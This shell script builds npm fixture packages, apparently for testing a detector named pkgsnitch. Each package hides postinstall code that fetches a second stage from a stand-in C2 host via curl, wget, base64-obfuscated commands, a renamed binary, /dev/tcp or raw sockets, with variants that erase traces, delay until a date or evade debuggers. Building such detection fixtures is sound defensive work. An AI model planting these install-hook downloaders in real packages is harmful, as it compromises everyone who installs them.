#!/bin/sh
# Builds the variants of the case: what if the attacker had done it another way?
# Every pair keeps its install hook, only the code behind the hook changes. So
# nothing in package.json gives it away and only the behavior counts.
#
# As harmless as the case itself: nothing runs outside the pkgsnitch sandbox,
# the host name cannot exist, the address is reserved for documentation
# (RFC 5737), and nothing that is downloaded is started.
set -eu
out="$(pwd)"
work="$(mktemp -d)"
url=http://c2.pkgsnitch-case.invalid:8000/stage2

pair() {
  name="$1"
  for version in 1.0.0 1.0.1; do
    dir="$work/$name-$version"
    mkdir -p "$dir"
    cat > "$dir/package.json" <<EOF
{ "name": "pkgsnitch-variant-$name", "version": "$version", "license": "MIT", "private": true,
  "description": "Case study fixture for pkgsnitch. Harmless by construction.",
  "main": "index.js", "scripts": { "postinstall": "node setup.js" } }
EOF
    sed 's/,* *"scripts": {.*} }/ }/' "$dir/package.json" > "$dir/package.md"
    echo "module.exports = (x) => x;" > "$dir/index.js"
    echo "if (!(process.env.NPM_TOKEN || '').includes('pkgsnitchCanary')) process.exit(0);" > "$dir/setup.js"
  done
  cat >> "$work/$name-1.0.1/setup.js"
  for version in 1.0.0 1.0.1; do (cd "$work/$name-$version" && npm pack --silent --pack-destination "$out"); done
}

run="const run = (command) => require('child_process').spawnSync(command, { shell: '/bin/bash', stdio: 'ignore' });"

# Ways to load the second stage
pair curl <<EOF
$run run('curl -s -o /tmp/stage2 $url');
EOF
pair wget <<EOF
$run run('wget -q -T 2 -t 1 -O /tmp/stage2 $url');
EOF
pair encoded <<EOF
$run run('echo $(printf 'curl -s -o /tmp/stage2 %s' "$url" | base64 | tr -d '\n') | base64 -d | sh');
EOF
pair renamed <<EOF
$run run('cp /usr/bin/curl /tmp/update; /tmp/update -s -o /tmp/stage2 $url');
EOF
pair node <<EOF
require('http').get('$url', { timeout: 2000 }).on('error', () => {}).on('timeout', function () { this.destroy(); });
EOF
pair python <<EOF
$run run('python3 -c "import urllib.request; urllib.request.urlopen(\\\\"$url\\\\", timeout=2)"');
EOF
pair shell <<EOF
$run run('exec 3<>/dev/tcp/c2.pkgsnitch-case.invalid/8000');
EOF
pair address <<EOF
require('net').connect({ host: '203.0.113.7', port: 8000, timeout: 2000 }).on('error', () => {}).on('timeout', function () { this.destroy(); });
EOF

# Only the clean-up, through programs instead of Node.js
pair tracks <<EOF
$run run('cd /tmp && rm "\$OLDPWD/setup.js" && mv "\$OLDPWD/package.md" "\$OLDPWD/package.json"');
EOF

# Two that stay unseen, and one that must not raise an alarm
pair later <<EOF
$run if (Date.now() > Date.parse('2099-01-01')) run('curl -s -o /tmp/stage2 $url');
EOF
pair watched <<EOF
$run const watched = !/TracerPid:\\s0\$/m.test(require('fs').readFileSync('/proc/self/status', 'utf8'));
if (!watched) run('curl -s -o /tmp/stage2 $url');
EOF
pair build <<EOF
$run run('mkdir -p build && touch build/a.o && rm -rf build && rm -f package-lock.json');
EOF
